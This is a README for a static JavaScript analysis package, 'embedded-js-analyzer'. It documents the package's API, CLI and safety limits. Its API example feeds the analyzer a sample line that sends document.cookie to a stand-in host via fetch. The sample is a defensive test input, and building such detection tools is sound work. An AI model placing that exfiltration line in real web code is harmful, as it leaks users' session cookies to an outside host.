# Embedded JavaScript Analyzer

Analyze JavaScript text for suspicious behavior, format source, and decode printable static Base64 strings. This package treats submitted code as data; it parses source text and does not evaluate, import, or execute it.

## Library API

```js
import { analyze, beautify, decodeStaticStrings } from 'embedded-js-analyzer';

const report = analyze("fetch('https://example.test/upload', { body: document.cookie });");
console.log(report.risk, report.findings);

const formatted = await beautify('const value={answer:42};');
const decoded = decodeStaticStrings("const payload='SGVsbG8gZnJvbSBzdGF0aWMgZGF0YQ==';");
console.log(formatted, decoded.decodedStrings);
```

`analyze(source)` returns a JSON-serializable report containing findings, indicators, decoded strings, diagnostics, and a bounded score. Findings include stable `ruleId` values and a human-readable message. Risk labels are `none`, `low`, `medium`, `high`, and `critical`; a critical label indicates a detected combination of a WebSocket message callback and dynamic execution. These are static signals for review, not proof that code is malicious or safe.

## CLI

```sh
jsdecoder analyze suspicious.js
jsdecoder analyze suspicious.js --json
cat suspicious.js | jsdecoder analyze - --json
jsdecoder beautify input.js
jsdecoder decode input.js
```

Commands read a UTF-8 file or stdin (`-`, also the default). `analyze --json` writes the complete report as JSON. The default analyze output is a concise human-readable summary. `beautify` writes formatted source (or the original source if it cannot be formatted). `decode` writes each printable decoded string to stdout and diagnostics to stderr. Diagnostics never include stack traces. A source larger than 2 MiB is rejected with exit code 2; usage and read errors exit with code 1; successful commands exit with code 0.

## Safety boundary

The CLI reads source as UTF-8 text and passes it to static analysis or formatting routines. It does not run the submitted JavaScript. Input is capped at 2 MiB, each decoded literal at 256 KiB, and total decoded output at 1 MiB. Do not treat static-analysis results as a sandbox or as a substitute for reviewing code in a controlled environment.
